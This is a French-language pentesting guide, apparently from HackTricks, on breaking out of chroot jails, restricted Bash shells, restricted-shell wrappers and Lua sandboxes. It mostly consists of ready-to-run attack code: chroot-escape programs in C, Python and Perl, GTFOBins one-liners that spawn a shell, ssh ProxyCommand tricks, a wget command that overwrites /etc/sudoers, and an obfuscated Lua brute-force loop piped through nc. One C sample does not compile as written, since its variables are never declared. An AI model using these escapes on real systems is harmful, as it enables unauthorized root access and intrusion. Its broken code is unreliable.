# <span class="translation-source-anchor" id="séchapper-des-jails"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>S’évader des prisons

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Recherchez dans** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **si vous pouvez exécuter un binaire ayant la propriété « Shell »**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Évasions de chroot

D’après [Wikipédia](https://en.wikipedia.org/wiki/Chroot#Limitations) : le mécanisme chroot **n’est pas conçu pour se défendre** contre des **utilisateurs** **privilégiés** (**root**). Sur la plupart des systèmes, les contextes chroot ne s’empilent pas correctement et les programmes exécutés dans un chroot **disposant de privilèges suffisants peuvent effectuer un second chroot pour s’en évader**.\
En général, cela signifie que pour s’évader, il faut être root dans le chroot.<sup>[[4]](#references)</sup>

> [!TIP]
> L’**outil** [**chw00t**](https://github.com/earthquake/chw00t) a été créé pour exploiter les scénarios suivants et s’échapper de `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + répertoire courant

> [!WARNING]
> Si vous êtes **root** dans un chroot, vous **pouvez vous en évader** en créant **un autre chroot**. Cela s’explique par le fait que deux chroots ne peuvent pas coexister (sous Linux). Ainsi, si vous créez un dossier, puis que vous **créez un nouveau chroot** dans ce nouveau dossier alors que **vous vous trouvez à l’extérieur** de celui-ci, vous vous retrouverez **à l’extérieur du nouveau chroot** et donc dans le système de fichiers.
>
> Cela se produit parce que chroot ne déplace généralement PAS votre répertoire de travail vers celui indiqué ; vous pouvez donc créer un chroot tout en restant à l’extérieur.<sup>[[4]](#references)[[5]](#references)</sup>

En général, vous ne trouverez pas le binaire `chroot` à l’intérieur d’une prison chroot, mais vous **pourriez compiler, téléverser et exécuter** un binaire :

<details>

<summary>C : break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + descripteur de fichier sauvegardé

> [!WARNING]
> Cela ressemble au cas précédent, mais ici, **l’attaquant stocke un descripteur de fichier vers le répertoire courant** , puis **crée le chroot dans un nouveau dossier**. Enfin, comme il a **accès** à ce **descripteur de fichier** situé **à l’extérieur** du chroot, il y accède et **s’en échappe**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C : break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + fork + UDS (sockets de domaine Unix)

> [!WARNING]
> Les descripteurs de fichier peuvent être transmis via des sockets de domaine Unix. Donc :
>
> - Créer un processus enfant (fork)
> - Créer des sockets de domaine Unix pour permettre au parent et à l’enfant de communiquer
> - Exécuter chroot dans un processus enfant, dans un dossier différent
> - Dans le processus parent, créer un descripteur de fichier (FD) vers un dossier situé en dehors du chroot du nouveau processus enfant
> - Transmettre ce FD au processus enfant via l’UDS
> - Le processus enfant effectue un chdir vers ce FD et, comme celui-ci se trouve en dehors de son chroot, il s’échappera de la prison.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + montage

> [!WARNING]
>
> - Monter le périphérique racine (/) dans un répertoire à l’intérieur du chroot
> - Effectuer un chroot vers ce répertoire
>
> C’est possible sous Linux.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Monter procfs dans un répertoire à l’intérieur du chroot (si ce n’est pas déjà fait)
> - Rechercher un PID dont l’entrée root/cwd est différente, par exemple : /proc/1/root
> - Effectuer un chroot vers cette entrée.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### Root(?) + fork

> [!WARNING]
>
> - Créer un processus enfant avec fork, effectuer un chroot vers un dossier différent, plus profond dans le système de fichiers, puis s’y déplacer avec cd
> - Depuis le processus parent, déplacer le dossier dans lequel se trouve le processus enfant vers un dossier situé avant le chroot de l’enfant
> - Ce processus enfant se retrouvera en dehors du chroot.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - La possibilité pour un processus de s’attacher à un autre avec `ptrace` dépend des identifiants, des capacités et des modules de sécurité activés, tels que Yama ; le débogage entre processus appartenant au même utilisateur peut donc être restreint par la politique du système.<sup>[[8]](#references)</sup>
> - Si l’attachement est autorisé, vous pouvez utiliser ptrace sur un processus et y exécuter du shellcode ([voir cet exemple](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Prisons Bash

### <span class="translation-source-anchor" id="enumeration"></span>Énumération

Obtenir des informations sur la prison :

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>Modifier PATH

Vérifier si vous pouvez modifier la variable d’environnement PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>Utiliser vim

Si Vim est disponible, définissez son option `shell` sur un shell que vous pouvez exécuter, puis invoquez `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-et-visionneuses-daide"></span><span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Paginateurs et visionneuses d’aide

De nombreux environnements restreints laissent tout de même des **pagineurs** ou des **visionneuses d’aide** disponibles. Il est généralement plus rapide de les détourner que d’essayer de reconstruire `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Si `git` est disponible, son option `--paginate` envoie la sortie vers `less` ou `$PAGER`, ce qui est utile lorsqu’il est possible de s’échapper du pagineur.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="one-liners-courantes-de-gtfobins"></span><span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Quelques commandes GTFOBins courantes

Une fois que vous savez quels binaires sont accessibles, commencez par tester les commandes évidentes permettant de lancer un shell :

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Si vous pouvez uniquement **injecter des arguments** dans une commande autorisée (au lieu de l’exécuter librement), consultez également **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>Créer un script

Vérifiez si vous pouvez créer un fichier exécutable contenant _/bin/bash_

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>Obtenir Bash via SSH

Si vous vous connectez via SSH, vous pouvez souvent demander au serveur d’exécuter un **autre programme** à la place du shell de connexion restreint.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Si `ssh` fait partie des rares binaires autorisés localement, rappelez-vous qu’il peut aussi être détourné comme **GTFOBin** ; ses options `LocalCommand` et `ProxyCommand` exécutent des commandes auxiliaires configurées localement.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Déclaration

Dans Bash, une référence nommée redirige les affectations vers une autre variable, tandis que l’ajout d’un élément à `BASH_CMDS` ajoute cette commande à la table de hachage interne des commandes de Bash.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

L’option `-O` de Wget écrit le contenu téléchargé dans le fichier de sortie spécifié ; si ce chemin est accessible en écriture, elle peut écraser un fichier tel que `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="wrappers-de-shell-restreints-git-shell-rssh-lshell"></span><span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Enveloppes de shell restreintes (`git-shell`, `rssh`, `lshell`)

Certains environnements ne vous donnent pas accès à un simple `rbash`, mais à des **enveloppes** telles que `git-shell`, `rssh` ou `lshell` :

- `git-shell` n’accepte que les commandes Git côté serveur, ainsi que tout ce qui se trouve dans `~/git-shell-commands/`. Si ce répertoire existe, exécutez `help` pour répertorier les actions personnalisées autorisées. Si vous pouvez y **écrire** , tout exécutable déposé dans ce répertoire devient accessible.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` n’autorisent généralement que `scp`, `sftp`, `rsync` ou des opérations de type Git. Dans ce cas, concentrez-vous d’abord sur les **mécanismes d’écriture de fichiers** : téléversez `authorized_keys`, un fichier de démarrage du shell ou un script auxiliaire vers un emplacement accessible en écriture, puis reconnectez-vous avec `ssh -t ...`.
- Si l’enveloppe ne fait que filtrer la ligne de commande, répertoriez les binaires accessibles, puis revenez à **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="other-tricks"></span>Autres astuces

À consulter également :

- [**Fireshell Security - Techniques pour contourner l’échappement d’un shell Linux restreint**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - Contourner les shells Linux restreints**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**La page suivante pourrait également vous intéresser :**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Jails Python

Des astuces pour s’échapper des jails Python sont disponibles sur la page suivante :


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Jails Lua

Sur cette page, vous trouverez les fonctions globales auxquelles vous avez accès dans Lua : [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Les fonctions standard `load`, `string.char` et `os.execute` permettent de construire et d’exécuter ce bloc de code lorsqu’elles sont disponibles.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Une fonction de table peut également être récupérée avec `rawget`, plutôt qu’avec la syntaxe à point.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Utilisez `pairs` pour parcourir une table de bibliothèque.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

L’ordre dans lequel `pairs` parcourt les indices d’une table n’est pas spécifié ; ne comptez donc pas sur la présence d’une fonction particulière en premier. Si vous devez exécuter une fonction précise, vous pouvez lancer une attaque par force brute en chargeant différents environnements Lua et en appelant la première fonction de la bibliothèque.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Obtenir un shell Lua interactif** : si vous êtes dans un shell Lua limité, vous pouvez en obtenir un nouveau (et, espérons-le, sans restrictions) en appelant `debug.debug()`, qui ouvre un mode interactif.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Chw00t : comment s’échapper de différentes solutions chroot (Bucsay Balazs, présentation et diapositives de DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Manuel de référence de GNU Bash – Le shell restreint](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – page de manuel Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – outil d’évasion de chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) – page de manuel Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – page de manuel Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – page de manuel Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – documentation de Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Commandes intégrées de Bash – Manuel de référence de GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Variables de Bash – Manuel de référence de GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Manuel de GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – page de manuel d’OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – page de manuel d’OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Manuel de référence de Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs : liste des vecteurs d’exploitation par injection d’arguments](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
